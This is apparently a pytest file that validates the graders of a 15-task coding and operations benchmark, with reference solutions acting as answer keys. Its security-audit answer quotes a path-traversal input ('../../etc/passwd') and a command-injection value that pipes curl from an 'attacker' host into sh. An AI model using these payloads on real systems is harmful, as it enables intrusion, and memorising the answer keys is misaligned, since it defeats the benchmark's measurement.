"""Proof that every suite-B grader can return BOTH answers.

A grader nobody has shown can return True is not a grader.  For each of the 15
tasks this file: materialises the fixture, asserts the baseline state the task
assumes, runs the grader against a known-good reference solution (expects
``success=True``), and runs it against a no-op (expects ``success=False``).

The reference solutions here are also the de-facto spec for what "solved"
means, and several of them exist to prove a *negative*: the flaky-test repair
must still kill mutants, the security audit must not flag the decoys.
"""
from __future__ import annotations

import shutil
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from farm.bench.tasks_b import TASKS_B, make_fixture  # noqa: E402
from farm.bench.fixtures_b._util import PytestRun, run_pytest  # noqa: E402

TASKS = {t.id: t for t in TASKS_B}


def test_timed_out_pytest_has_no_pass_rate():
    run = PytestRun(rc=124, stdout="<<TIMEOUT>>", outcomes={}, timed_out=True)
    assert run.pass_rate is None
    assert run.green is False


# --------------------------------------------------------------------------
# a Sandbox stand-in: the real one is exercised by its own suite; here we only
# need `root` and `touched`, which is all any suite-B grader reads.
# --------------------------------------------------------------------------
class FakeSandbox:
    def __init__(self, root: Path) -> None:
        self.root = Path(root)
        self._touched: set[str] = set()

    @property
    def touched(self) -> set[str]:
        return set(self._touched)

    def resolve(self, rel: str) -> Path:
        return self.root / rel

    def write(self, rel: str, text: str) -> None:
        p = self.root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8", newline="\n")
        self._touched.add(rel)

    def delete(self, rel: str) -> None:
        p = self.root / rel
        if p.exists():
            p.unlink()
        self._touched.add(rel)


def fresh(task_id: str) -> tuple[FakeSandbox, Path]:
    task = TASKS[task_id]
    root = make_fixture(task)
    return FakeSandbox(root), root


# ==========================================================================
# reference solutions
# ==========================================================================

def solve_rename_ledgerd(sb: FakeSandbox) -> str:
    root = sb.root
    src = (root / "ledgerd/txn_store.py").read_text().replace("TxnStore", "LedgerStore")
    sb.write("ledgerd/ledger_store.py", src)
    sb.delete("ledgerd/txn_store.py")
    for rel in ("ledgerd/__init__.py", "ledgerd/api.py", "ledgerd/replay.py"):
        text = (root / rel).read_text()
        sb.write(rel, text.replace("ledgerd.txn_store", "ledgerd.ledger_store")
                          .replace("TxnStore", "LedgerStore"))
    sb.write("ledgerd/settings.py",
             (root / "ledgerd/settings.py").read_text()
             .replace('"ledgerd.txn_store:TxnStore"', '"ledgerd.ledger_store:LedgerStore"'))
    return ("Renamed `TxnStore` -> `LedgerStore` and `ledgerd/txn_store.py` -> "
            "`ledgerd/ledger_store.py` across `ledgerd/__init__.py`, `ledgerd/api.py`, "
            "`ledgerd/replay.py` and the string plugin path in `ledgerd/settings.py`. "
            "Left `vendor/acme_sdk/client.py` alone: `TxnStoreLegacy` is a vendored "
            "third-party name and its WIRE_NAME is an external contract.")


def solve_iface_metrics(sb: FakeSandbox) -> str:
    sb.write("metrics/sink.py", '''"""Sink interface (v2 -- Sample transport)."""
from __future__ import annotations

import abc

from metrics.sample import Sample


class Sink(abc.ABC):
    @abc.abstractmethod
    def emit(self, sample: Sample) -> None:
        """Record one sample."""

    def flush(self) -> None:
        return None
''')
    sb.write("metrics/sinks/stdout_sink.py", '''from __future__ import annotations

from metrics.sample import Sample
from metrics.sink import Sink


def _render(sample: Sample) -> str:
    tags = sample.tag_dict()
    suffix = "{" + ",".join(f"{k}={v}" for k, v in tags.items()) + "}" if tags else ""
    return f"{sample.name}={sample.value}{sample.unit}{suffix}"


class StdoutSink(Sink):
    def __init__(self) -> None:
        self.lines: list[str] = []

    def emit(self, sample: Sample) -> None:
        self.lines.append(_render(sample))
''')
    sb.write("metrics/sinks/buffer_sink.py", '''from __future__ import annotations

from metrics.sample import Sample
from metrics.sink import Sink


class BufferSink(Sink):
    def __init__(self, limit: int = 256) -> None:
        self.limit = limit
        self.buf: list[Sample] = []

    def emit(self, sample: Sample) -> None:
        if len(self.buf) >= self.limit:
            self.buf.pop(0)
        self.buf.append(sample)

    def flush(self) -> None:
        self.buf.clear()
''')
    sb.write("metrics/sinks/rollup_sink.py", '''from __future__ import annotations

from metrics.sample import Sample
from metrics.sink import Sink


class RollupSink(Sink):
    """Sums by metric name."""

    def __init__(self) -> None:
        self.totals: dict[str, float] = {}

    def emit(self, sample: Sample) -> None:
        self.totals[sample.name] = self.totals.get(sample.name, 0.0) + float(sample.value)
''')
    sb.write("metrics/collector.py", '''"""Call site 1: scrapes counters off a source object."""
from __future__ import annotations

from metrics.sample import Sample
from metrics.sink import Sink


class Collector:
    def __init__(self, sink: Sink) -> None:
        self.sink = sink

    def collect(self, counters: dict[str, float], host: str) -> int:
        n = 0
        for name, value in sorted(counters.items()):
            self.sink.emit(Sample(name, float(value), tags=(("host", host),)))
            n += 1
        return n
''')
    sb.write("metrics/scheduler.py", '''"""Call site 2: periodic gauge push."""
from __future__ import annotations

from metrics.sample import Sample
from metrics.sink import Sink


class Scheduler:
    def __init__(self, sink: Sink) -> None:
        self.sink = sink
        self.ticks = 0

    def tick(self, queue_depth: int) -> None:
        self.ticks += 1
        self.sink.emit(Sample("queue.depth", float(queue_depth), unit="gauge"))
        self.sink.emit(Sample("scheduler.ticks", float(self.ticks), unit="gauge"))
''')
    return ("Migrated `Sink.emit` to take a `Sample`, updated StdoutSink, BufferSink and "
            "RollupSink plus both call sites. `compat/legacy_sink.py` intentionally stays "
            "on the v1 signature -- it is the frozen 1.x plugin contract.")


def solve_deadcode_jobs(sb: FakeSandbox) -> str:
    sb.write("jobs/handlers.py", '''"""Job handlers."""
from __future__ import annotations


def run_backfill(since: str = "0", batch: int = 500) -> dict:
    """Called directly by jobs/cli.py."""
    return {"job": "backfill", "since": since, "batch": batch}


def run_reindex(shard: int = 0) -> dict:
    """Reached only via ENTRY_POINTS in jobs/registry.py."""
    return {"job": "reindex", "shard": shard}


def run_vacuum(full: bool = False) -> dict:
    """Reached only via the jobs-vacuum console_script in setup.cfg."""
    return {"job": "vacuum", "full": full}
''')
    return ("Removed `_legacy_chunker` (dead since 3.0), `_old_progress_bar` (dead since "
            "2.7) and `compute_shard_hint` (its only caller was `_legacy_chunker`). Kept "
            "`run_reindex` (string dispatch in `jobs/registry.py`) and `run_vacuum` "
            "(console_scripts in setup.cfg) -- neither has a direct python caller.")


def solve_extract_formatting(sb: FakeSandbox) -> str:
    root = sb.root
    report = (root / "app/report.py").read_text()
    start = report.index("def format_money(")
    end = report.index("def summarize(")
    helpers = report[start:end].rstrip() + "\n"
    sb.write("app/formatting.py", '''"""Currency and number formatting, extracted from app/report.py."""
from __future__ import annotations

from decimal import Decimal, ROUND_HALF_EVEN

CURRENCY_SYMBOLS = {"USD": "$", "EUR": "\\u20ac", "GBP": "\\u00a3"}


''' + helpers)
    head = report[:start].replace(
        "from decimal import Decimal, ROUND_HALF_EVEN",
        "from app.formatting import CURRENCY_SYMBOLS, format_money, format_pct, humanize_bytes",
    )
    sb.write("app/report.py", head + report[end:])
    return ("Extracted `format_money`, `format_pct` and `humanize_bytes` into "
            "`app/formatting.py`; `app/report.py` now imports them. Did not touch "
            "`app/legacy_format.py` -- its `format_money` truncates rather than rounding "
            "and reusing it would break `tests/test_report.py`.")


def solve_dedupe_loaders(sb: FakeSandbox) -> str:
    sb.write("ingest/_common.py", '''"""Shared row parsing for every delimited loader."""
from __future__ import annotations

from dataclasses import dataclass
from pathlib import Path


@dataclass
class Row:
    lineno: int
    fields: tuple


def _coerce(value: str):
    text = value.strip()
    if text == "":
        return None
    if text.lower() in ("true", "false"):
        return text.lower() == "true"
    try:
        return int(text)
    except ValueError:
        pass
    try:
        return float(text)
    except ValueError:
        return text


def iter_lines(text: str):
    # BOM fix (2024-11, from csv_loader) + comment fix (2025-02, from tsv_loader).
    if text.startswith("\\ufeff"):
        text = text[1:]
    for i, line in enumerate(text.split("\\n"), start=1):
        if line.startswith("#") or line == "":
            continue
        yield i, line


def load_string(text: str, delimiter: str) -> list[Row]:
    return [Row(i, tuple(_coerce(p) for p in line.split(delimiter)))
            for i, line in iter_lines(text)]


def load(path, delimiter: str) -> list[Row]:
    return load_string(Path(path).read_text(encoding="utf-8"), delimiter)
''')
    for rel, delim, suffix, title in (
        ("ingest/csv_loader.py", '","', '".csv"', "CSV"),
        ("ingest/tsv_loader.py", r'"\t"', '".tsv"', "TSV"),
    ):
        sb.write(rel, f'''"""{title} ingest loader -- a thin binding over ingest._common."""
from __future__ import annotations

from ingest import _common
from ingest._common import Row, _coerce  # re-exported for downstream callers

DELIMITER = {delim}
EXPECTED_SUFFIX = {suffix}


def load(path):
    return _common.load(path, DELIMITER)


def load_string(text: str):
    return _common.load_string(text, DELIMITER)
''')
    return ("Unified both loaders on `ingest/_common.py`. The shared implementation carries "
            "BOTH divergent fixes: the UTF-8 BOM strip that only `csv_loader` had, and the "
            "`#` comment skip that only `tsv_loader` had. Public names `load`/`load_string` "
            "on both modules are unchanged.")


def solve_untested_billing(sb: FakeSandbox) -> str:
    sb.write("tests/test_proration.py", '''"""Tests written against README.md, not against the implementation."""
import pytest

from billing.proration import next_billing_day, plan_price, prorate


def test_prorate_is_inclusive_of_the_start_day():
    assert prorate(3000, 15, 30) == 1600
    assert prorate(3000, 1, 30) == 3000
    assert prorate(3000, 30, 30) == 100


def test_prorate_validates_inputs():
    with pytest.raises(ValueError):
        prorate(3000, 0, 30)
    with pytest.raises(ValueError):
        prorate(3000, 31, 30)
    with pytest.raises(ValueError):
        prorate(-1, 1, 30)


def test_plan_price_discounts_only_seats_after_the_first():
    assert plan_price(1000, 1, 20) == 1000
    assert plan_price(1000, 3, 20) == 2600
    assert plan_price(1000, 2, 0) == 2000


def test_plan_price_validates_inputs():
    with pytest.raises(ValueError):
        plan_price(1000, 0, 20)
    with pytest.raises(ValueError):
        plan_price(1000, 2, 101)


def test_next_billing_day_clamps_and_never_wraps():
    assert next_billing_day(31, 28) == 28
    assert next_billing_day(15, 31) == 15
    assert next_billing_day(29, 28) == 28
''')
    return ("Wrote tests/test_proration.py covering all three functions against the README "
            "specification. `prorate` is off by one (exclusive of the start day), "
            "`plan_price` applies the discount to seat 1 as well, and `next_billing_day` "
            "wraps modulo instead of clamping.")


def solve_mock_sync(sb: FakeSandbox) -> str:
    sb.write("tests/test_client.py", '''"""No network, no wall clock."""
import pytest

import sync.client as client


class FakeResponse:
    def __init__(self, payload, status=200):
        self._payload = payload
        self.status_code = status

    def raise_for_status(self):
        if self.status_code >= 400:
            raise RuntimeError(f"HTTP {self.status_code}")

    def json(self):
        return self._payload


class FakeSession:
    def __init__(self, response):
        self.response = response
        self.calls = []

    def get(self, url, params=None, timeout=None):
        self.calls.append((url, params, timeout))
        return self.response


ORDERS = {"orders": [
    {"id": "o1", "status": "open", "updated_at": 100.0},
    {"id": "o2", "status": "cancelled", "updated_at": 100.0},
    {"id": "o3", "status": "shipped", "updated_at": 9000.0},
]}


@pytest.fixture
def session(monkeypatch):
    s = FakeSession(FakeResponse(ORDERS))
    monkeypatch.setattr(client, "_session", s)
    return s


def test_fetch_orders_happy_path(session):
    out = client.fetch_orders("acct-1", since=42)
    assert [o["id"] for o in out] == ["o1", "o3"]
    url, params, timeout = session.calls[0]
    assert url.endswith("/accounts/acct-1/orders")
    assert params == {"since": 42}
    assert timeout == client.TIMEOUT_S


def test_cancelled_orders_are_excluded(session):
    assert all(o["status"] != "cancelled" for o in client.fetch_orders("acct-1"))


def test_http_error_propagates(monkeypatch):
    monkeypatch.setattr(client, "_session", FakeSession(FakeResponse({}, status=503)))
    with pytest.raises(RuntimeError):
        client.fetch_orders("acct-1")


def test_stale_orders_uses_a_faked_clock(session, monkeypatch):
    monkeypatch.setattr(client.time, "time", lambda: 10_000.0)
    stale = client.stale_orders("acct-1", max_age_s=3600)
    assert [o["id"] for o in stale] == ["o1"]
''')
    return ("Wrote tests/test_client.py. The module-level `_session` and `time.time` are "
            "both monkeypatched, so nothing opens a socket and nothing reads the wall "
            "clock. Covers the happy path, the cancelled filter, the HTTP-error path and "
            "the stale-order window.")


def solve_edgecase_duration(sb: FakeSandbox) -> str:
    sb.write("tests/test_duration_edges.py", '''"""Edge cases from README.md that the implementation does not honour."""
import pytest

from parsing.duration import parse_duration


@pytest.mark.parametrize("text", ["", "   ", "\\t"])
def test_empty_input_is_an_error(text):
    with pytest.raises(ValueError):
        parse_duration(text)


def test_unknown_unit_is_an_error():
    with pytest.raises(ValueError):
        parse_duration("5x")


def test_malformed_input_is_an_error():
    with pytest.raises(ValueError):
        parse_duration("abc")


def test_bare_integer_means_seconds():
    assert parse_duration("90") == 90
    assert parse_duration("0") == 0


def test_case_insensitive_and_spaces_ignored():
    assert parse_duration("1H 30M") == 5400
    assert parse_duration(" 2D ") == 172800
''')
    return ("Added tests/test_duration_edges.py covering the four specified behaviours the "
            "implementation gets wrong: empty/whitespace input returns 0 instead of "
            "raising, an unknown unit is silently worth 0 seconds, a bare integer returns "
            "0 instead of seconds, and uppercase/spaced input returns 0.")


def solve_repro_pricing(sb: FakeSandbox) -> str:
    sb.write("tests/test_bug_4471.py", '''"""BUG-4471: coupon applied twice when the order has a service line."""
from store.pricing import order_total

ORDER_88213 = {
    "items": [
        {"type": "goods", "price_cents": 1999, "qty": 2},
        {"type": "service", "price_cents": 500, "qty": 1},
    ],
    "tax_bp": 0,
}


def test_bug_4471_coupon_not_double_applied_to_service_lines():
    # subtotal 4498, SAVE20 -> discount 899, total 3599. Observed: 3499.
    assert order_total(ORDER_88213, {"pct": 20}) == 3599
''')
    return ("Added tests/test_bug_4471.py reproducing order #88213: subtotal 4498, a 20% "
            "coupon should discount 899 for a total of 3599, but `order_total` discounts "
            "the service line a second time and returns 3499. The truncated tax and the "
            "zero-quantity receipt lines on the same ticket are intended behaviour and are "
            "not covered.")


def solve_flaky_alerts(sb: FakeSandbox) -> str:
    sb.write("tests/conftest.py", '''"""Cause 2: `alerts.dedupe._SEEN` is process-global, so the suppression
window leaked between test files and the result depended on file order."""
import pytest

from alerts.dedupe import reset_seen


@pytest.fixture(autouse=True)
def _isolate_suppression_window():
    reset_seen()
    yield
    reset_seen()
''')
    sb.write("tests/test_dedupe.py", '''from alerts.dedupe import merge_alerts, remember
from tests.sample_data import ALERTS


def test_merge_keeps_highest_severity():
    out = merge_alerts(ALERTS)
    assert out["payments"]["severity"] == "critical"
    assert out["search"]["severity"] == "error"


def test_busiest_service():
    # Cause 1: this used to read `next(iter(set(out)))`, i.e. set iteration
    # order, which is PYTHONHASHSEED-dependent. Rank by the count instead --
    # which is what the test was always trying to assert.
    out = merge_alerts(ALERTS)
    busiest = max(out, key=lambda svc: out[svc]["count"])
    assert busiest == "payments"
    assert out["payments"]["count"] == 3


def test_repeat_is_suppressed():
    assert remember("fp-shared") is True
    assert remember("fp-shared") is False
''')
    sb.write("tests/test_state.py", '''from alerts.dedupe import remember


def test_first_sighting():
    assert remember("fp-shared") is True


def test_distinct_fingerprints():
    assert remember("fp-unique-a") is True
    assert remember("fp-unique-b") is True
''')
    return ("Two causes. (1) `test_busiest_service` ranked services by `next(iter(set(...)))` "
            "-- set iteration order varies with PYTHONHASHSEED; it now ranks by count, "
            "which is what it meant. (2) `alerts.dedupe._SEEN` is process-global, so "
            "`test_first_sighting` only passed when its file ran first; an autouse fixture "
            "in tests/conftest.py calls `reset_seen()` around every test. No assertion was "
            "weakened and no test was skipped.")


def solve_log_triage(sb: FakeSandbox) -> str:
    return (
        "Root cause / initiating failure: at 02:41:09Z `logrotate` refused to rotate "
        "`/var/log/payments/*.log` because the directory's owner changed from uid 1002 to "
        "uid 1099 (CHANGE-8812, the 2.11 runtime-image migration) and "
        "`etc/logrotate.d/payments` has no `su` directive. That is the first thing that "
        "actually went wrong.\n\n"
        "Chain: payments-api writes ~2.5 GB/hour of request logs and those logs stopped "
        "being rotated at 02:41. `diskmon` shows /var climbing from 58% to 100% over the "
        "next six hours on the single 200 GB volume that also holds the database. At "
        "08:02:14Z postgres hit `No space left on device` writing WAL and PANICked, which "
        "took payments-api's connection pool down, which produced the 503 storm, the open "
        "circuit breaker on checkout-web and the supervisord restart loop -- roughly 2,200 "
        "ERROR/CRIT lines, none of them causal.\n\n"
        "The two loudest-looking alternatives are documented in `docs/RUNBOOK.md` as "
        "permanent background noise and are ruled out: the 09:02Z OOM kill of the nightly "
        "indexer happens weekly by design, and the x509 expiry warnings belong to a probe "
        "for a service decommissioned in July. Fix the rotation, reclaim /var, then restart "
        "postgres."
    )


def solve_bash_pipeline(sb: FakeSandbox) -> str:
    sb.write("scripts/top_offenders.sh", r'''#!/usr/bin/env bash
# Top 5 client IPs by 5xx count in logs/access.log (see README.md).
set -euo pipefail
export LC_ALL=C
cd "$(dirname "$0")/.."

awk '
FNR == NR {
    line = $0
    sub(/#.*/, "", line)
    gsub(/[ \t\r]/, "", line)
    if (line != "") allow[line] = 1
    next
}
/^[^ ]+ [^ ]+ [^ ]+ \[[^]]+\] "[^"]+" [0-9][0-9][0-9] ([0-9]+|-)$/ {
    status = $(NF - 1) + 0
    if (status >= 500 && status <= 599 && !($1 in allow)) count[$1]++
}
END { for (ip in count) printf "%d\t%s\n", count[ip], ip }
' conf/allowlist.txt logs/access.log \
    | sort -k1,1nr -k2,2 \
    | head -5
''')
    return ("Wrote scripts/top_offenders.sh: an awk pass that loads conf/allowlist.txt "
            "first, then matches only well-formed combined-format lines in "
            "logs/access.log, counts 500-599 by client IP excluding allowlisted probes, "
            "and sorts count-desc then IP-asc. logs/access.log.1 is not read.")


def solve_container_debug(sb: FakeSandbox) -> str:
    text = (sb.root / "deploy/docker-compose.yml").read_text()
    text = text.replace("      - ./data:/var/lib/api/data\n",
                        "      - apidata:/var/lib/api/data\n")
    text = text.rstrip("\n") + "\n\nvolumes:\n  apidata:\n"
    sb.write("deploy/docker-compose.yml", text)
    return (
        "Root cause: the image runs as `USER app` (uid 10001) and the Dockerfile chowns "
        "`/var/lib/api/data` to 10001 at build time, but the compose file bind-mounts the "
        "host directory `./data` (`/srv/deploy/data`, uid 0 gid 0 mode 0755 per the "
        "captured `docker inspect`) over that path at runtime. The bind mount shadows the "
        "image's ownership, so the entrypoint's first write -- `api.pid` -- fails with "
        "Permission denied, `set -e` kills PID 1, and `restart: always` produces the loop "
        "(47 restarts, exit code 1).\n\n"
        "Fix: replaced the host bind mount with a named volume `apidata`, which Docker "
        "initialises from the image path and therefore with the image's ownership. The "
        "state directory is still mounted and the container still runs as uid 10001.\n\n"
        "Not the cause: the worker's `connection refused` retries against redis succeeded "
        "after three attempts, and the utcnow DeprecationWarning storm is cosmetic -- both "
        "are downstream of api being absent."
    )


def solve_security_audit(sb: FakeSandbox) -> str:
    return (
        "Two exploitable findings.\n\n"
        "1. Path traversal in `download_report` (svc/reports.py). It does "
        "`os.path.join(REPORT_DIR, name)` with no normalisation, and `name` is passed "
        "straight from the query string by `handle_download` in svc/app.py, which is "
        "unauthenticated. `?name=../../etc/passwd` reads any file the service user can "
        "read. Compare `delete_report`, which does resolve and containment-check "
        "correctly -- do the same here.\n\n"
        "2. Command injection in `run_export` (svc/exporter.py). `build_command` "
        "interpolates the user-supplied `target` into a shell string and `run_export` "
        "passes it to `subprocess.run(..., shell=True)`. `target=\"x; curl attacker|sh\"` "
        "executes arbitrary commands. The format allowlist does not help because the "
        "injection is in `target`, not `fmt`. Drop `shell=True` and pass an argv list, as "
        "`run_local_dump` already does.\n\n"
        "Not findings, per the SEC-1102 notes in the code: the md5 in `hash_token` is a "
        "cache key with `usedforsecurity=False` and never crosses a trust boundary, and the "
        "`random` in `retry.jitter` is backoff de-synchronisation, not a token source. "
        "Neither is a vulnerability and both are already triaged."
    )


def solve_metrics_triage(sb: FakeSandbox) -> str:
    return (
        "One service is in breach: **payments**, objective 1 (availability). It served "
        "1,240 5xx responses out of 82,000 total, which is 1.51% -- over the 1.0% "
        "threshold. Its p95 (0.402 s) and queue_depth (90) are both fine.\n\n"
        "The two alarming numbers belong to services that are within their objectives. "
        "media has the largest raw error count in the dump, 9,000 5xx, but it served "
        "4,000,000 requests, so its rate is 0.23% and it is comfortably inside objective 1 "
        "-- objective 1 is a ratio, not a count. search has the worst latency number, a p99 "
        "of 2.412 s, but the SLO is defined on p95, which is 0.312 s; its long tail is the "
        "documented cold-shard read behaviour and is not an SLO violation. mailer's "
        "queue_depth of 4,300 is the closest near-miss on objective 3 but is under 5,000."
    )


REFERENCE = {
    "refactor.rename_ledgerd": solve_rename_ledgerd,
    "refactor.iface_metrics": solve_iface_metrics,
    "refactor.deadcode_jobs": solve_deadcode_jobs,
    "refactor.extract_formatting": solve_extract_formatting,
    "refactor.dedupe_loaders": solve_dedupe_loaders,
    "testing.untested_billing": solve_untested_billing,
    "testing.mock_sync": solve_mock_sync,
    "testing.edgecase_duration": solve_edgecase_duration,
    "testing.repro_pricing": solve_repro_pricing,
    "testing.flaky_alerts": solve_flaky_alerts,
    "ops.log_triage": solve_log_triage,
    "ops.bash_pipeline": solve_bash_pipeline,
    "ops.container_debug": solve_container_debug,
    "ops.security_audit": solve_security_audit,
    "ops.metrics_triage": solve_metrics_triage,
}

NOOP_ANSWER = ("I looked at the repository and everything appears to be in order; "
               "no changes were necessary.")


# ==========================================================================
# suite-level invariants
# ==========================================================================

def test_suite_shape():
    assert len(TASKS_B) == 15
    assert {t.domain for t in TASKS_B} == {"refactoring", "testing", "operations"}
    for domain in ("refactoring", "testing", "operations"):
        assert sum(1 for t in TASKS_B if t.domain == domain) == 5
    assert len(REFERENCE) == 15 and set(REFERENCE) == set(TASKS)
    for t in TASKS_B:
        assert t.prompt.strip() and len(t.prompt) > 120, t.id
        assert callable(t.grade)


def test_make_fixture_is_idempotent():
    task = TASKS["refactor.deadcode_jobs"]
    root = make_fixture(task)
    (root / "jobs/handlers.py").write_text("# clobbered\n")
    (root / "junk.py").write_text("# junk\n")
    root2 = make_fixture(task)
    assert root2 == root
    assert "run_backfill" in (root / "jobs/handlers.py").read_text()
    assert not (root / "junk.py").exists()


# ==========================================================================
# baselines -- the state each task assumes when the arm starts
# ==========================================================================

def _outcome(run, node: str) -> str:
    """`run.outcomes[node]` with a diagnosis instead of a KeyError.

    `run_pytest` returns a PytestRun on TIMEOUT too -- rc=124, "<<TIMEOUT>>" in
    stdout, and whatever outcomes it managed to parse, which under load is none.
    The bare subscript then raised `KeyError: 'tests/test_compat.py::...'`, which
    names a FILE PATH and reads like a missing fixture. That is how a load-induced
    timeout during a live grid spent an audit looking like a broken fixture
    (SPEC 293). Say which of the two it is.
    """
    if node in run.outcomes:
        return run.outcomes[node]
    if run.rc == 124 or "<<TIMEOUT>>" in run.stdout:
        raise AssertionError(
            f"inner pytest TIMED OUT before reporting {node} — this is a load "
            f"symptom, not a fixture defect (rc={run.rc}, "
            f"{len(run.outcomes)} outcomes parsed)")
    raise AssertionError(
        f"{node} was never reported by the suite (rc={run.rc}); "
        f"collected: {sorted(run.outcomes)[:6]}")


def test_baseline_refactoring():
    _, r1 = fresh("refactor.rename_ledgerd")
    run = run_pytest(r1)
    assert not run.green, "R1 must start red (tests already use the new names)"
    assert (r1 / "vendor/acme_sdk/client.py").exists()

    _, r2 = fresh("refactor.iface_metrics")
    run = run_pytest(r2)
    assert _outcome(run, "tests/test_compat.py::test_legacy_signature_is_frozen") == "PASSED"
    assert _outcome(run, "tests/test_sinks.py::test_interface_takes_a_sample") == "FAILED"

    _, r3 = fresh("refactor.deadcode_jobs")
    assert run_pytest(r3).green, "R3 must start green -- it is a deletion task"

    _, r4 = fresh("refactor.extract_formatting")
    assert not (r4 / "app/formatting.py").exists()
    assert not run_pytest(r4).green

    _, r5 = fresh("refactor.dedupe_loaders")
    run = run_pytest(r5)
    assert _outcome(run, "tests/test_unified.py::test_tsv_strips_bom_too") == "FAILED"
    assert _outcome(run, "tests/test_unified.py::test_csv_skips_comments_too") == "FAILED"
    assert _outcome(run, "tests/test_csv.py::test_bom_is_stripped") == "PASSED"


def test_baseline_testing():
    _, t1 = fresh("testing.untested_billing")
    assert not list((t1 / "tests").glob("test_proration*"))
    assert run_pytest(t1).green

    _, t2 = fresh("testing.mock_sync")
    assert "requests" in (t2 / "sync/client.py").read_text()

    _, t3 = fresh("testing.edgecase_duration")
    assert run_pytest(t3).green, "the happy-path tests pass; the edge cases are missing"

    _, t4 = fresh("testing.repro_pricing")
    assert run_pytest(t4).green, "the shipped suite is green -- the S2 is unreproduced"
    assert "BUG-4471" in (t4 / "BUGREPORT.md").read_text()

    _, t5 = fresh("testing.flaky_alerts")
    greens = 0
    for seed in range(6):
        order = ("tests/test_dedupe.py", "tests/test_state.py")
        if seed % 2:
            order = tuple(reversed(order))
        if run_pytest(t5, *order, env_extra={"PYTHONHASHSEED": str(seed)}).green:
            greens += 1
    assert greens < 6, "T5 must actually be flaky across seeds/orderings"


def test_baseline_operations():
    _, o1 = fresh("ops.log_triage")
    lines = (o1 / "var/log/platform.log").read_text().splitlines()
    assert len(lines) == 4000
    initiating = [i for i, ln in enumerate(lines) if "logrotate" in ln and "WARN " in ln]
    assert len(initiating) == 1, "exactly one initiating WARN"
    idx = initiating[0]
    assert 400 < idx < 1600, f"initiating event must be mid-file, got line {idx}"
    panic = next(i for i, ln in enumerate(lines) if "PANIC" in ln)
    oom = next(i for i, ln in enumerate(lines) if "oom-killer" in ln)
    assert idx < panic < oom, "the quiet cause must precede both loud events"
    loud = sum(1 for ln in lines if " ERROR" in ln or " CRIT" in ln)
    assert loud > 1500, "the cascade must dominate the log by volume"

    _, o2 = fresh("ops.bash_pipeline")
    assert not (o2 / "scripts/top_offenders.sh").exists()
    assert (o2 / "logs/access.log.1").exists(), "the rotated-file trap must be present"

    _, o3 = fresh("ops.container_debug")
    import yaml
    doc = yaml.safe_load((o3 / "deploy/docker-compose.yml").read_text())
    vols = doc["services"]["api"]["volumes"]
    assert any(str(v).startswith("./data:") for v in vols), "starts with the bad bind mount"

    _, o4 = fresh("ops.security_audit")
    src = (o4 / "svc/exporter.py").read_text()
    assert "shell=True" in src

    _, o5 = fresh("ops.metrics_triage")
    dump = (o5 / "metrics/scrape.prom").read_text()
    assert 'http_requests_total{service="payments",status="500"}' in dump


# ==========================================================================
# every grader must return True for a reference solution
# ==========================================================================

@pytest.mark.parametrize("task_id", list(REFERENCE))
def test_reference_solution_grades_success(task_id):
    sb, _root = fresh(task_id)
    answer = REFERENCE[task_id](sb)
    grade = TASKS[task_id].grade(sb, answer)
    assert grade.success is True, f"{task_id}: {grade.detail}"
    assert grade.partial >= 0.99, f"{task_id}: partial={grade.partial} {grade.detail}"
    assert grade.regressions == 0, f"{task_id}: {grade.detail}"
    assert grade.hallucinated == 0, f"{task_id}: answer referenced a non-existent name"
    assert grade.unnecessary_mods == 0, f"{task_id}: touched files outside reference_files"


# ==========================================================================
# ...and False for a no-op
# ==========================================================================

@pytest.mark.parametrize("task_id", list(REFERENCE))
def test_noop_grades_failure(task_id):
    sb, _root = fresh(task_id)
    grade = TASKS[task_id].grade(sb, NOOP_ANSWER)
    assert grade.success is False, f"{task_id} accepted a no-op: {grade.detail}"
    assert 0.0 <= grade.partial < 1.0


# ==========================================================================
# targeted negative cases -- the graders that exist to catch specific cheats
# ==========================================================================

def test_worthless_tests_are_rejected():
    """A test suite that agrees with the bug passes on the shipped code and is
    therefore green on nothing that matters. It must not score success."""
    sb, _ = fresh("testing.untested_billing")
    sb.write("tests/test_proration.py", '''from billing.proration import next_billing_day, plan_price, prorate


def test_prorate():
    assert prorate(3000, 15, 30) == 1500          # agrees with the off-by-one


def test_plan_price():
    assert plan_price(1000, 3, 20) == 2400        # agrees with the discount bug


def test_next_billing_day():
    assert next_billing_day(31, 28) == 3          # agrees with the wrap bug
''')
    grade = TASKS["testing.untested_billing"].grade(sb, "wrote tests")
    assert grade.success is False
    assert "green_on_reference=False" in grade.detail


def test_vacuous_tests_are_rejected():
    """Tests that pass on the fixed module AND on every mutant assert nothing."""
    sb, _ = fresh("testing.edgecase_duration")
    sb.write("tests/test_duration_edges.py", '''from parsing.duration import parse_duration


def test_a():
    assert parse_duration is not None


def test_b():
    assert callable(parse_duration)


def test_c():
    assert True
''')
    grade = TASKS["testing.edgecase_duration"].grade(sb, "added tests")
    assert grade.success is False
    assert "SURVIVING MUTANTS" in grade.detail


def test_deleting_the_flaky_test_is_not_a_repair():
    sb, _ = fresh("testing.flaky_alerts")
    sb.write("tests/conftest.py",
             "import pytest\nfrom alerts.dedupe import reset_seen\n\n\n"
             "@pytest.fixture(autouse=True)\ndef _iso():\n    reset_seen()\n    yield\n")
    sb.write("tests/test_dedupe.py", '''import pytest

from alerts.dedupe import merge_alerts, remember
from tests.sample_data import ALERTS


def test_merge_keeps_highest_severity():
    out = merge_alerts(ALERTS)
    assert out["payments"]["severity"] == "critical"


@pytest.mark.skip(reason="flaky")
def test_busiest_service():
    pass


def test_repeat_is_suppressed():
    assert remember("x") is True
''')
    grade = TASKS["testing.flaky_alerts"].grade(sb, "skipped the flaky test")
    assert grade.success is False
    assert "no_skip_or_xfail=False" in grade.detail


def test_dead_code_removal_that_breaks_dynamic_dispatch_is_a_regression():
    sb, root = fresh("refactor.deadcode_jobs")
    handlers = (root / "jobs/handlers.py").read_text()
    cut = handlers[:handlers.index("def run_reindex(")]
    sb.write("jobs/handlers.py", cut)
    grade = TASKS["refactor.deadcode_jobs"].grade(sb, "removed everything unreferenced")
    assert grade.success is False
    assert grade.regressions >= 1, grade.detail


def test_migrating_the_frozen_compat_sink_is_a_failure():
    sb, root = fresh("refactor.iface_metrics")
    solve_iface_metrics(sb)
    sb.write("compat/legacy_sink.py", '''from __future__ import annotations

from metrics.sample import Sample


class LegacySink:
    API_VERSION = 2

    def __init__(self) -> None:
        self.seen: list = []

    def emit(self, sample: Sample) -> None:
        self.seen.append(sample)
''')
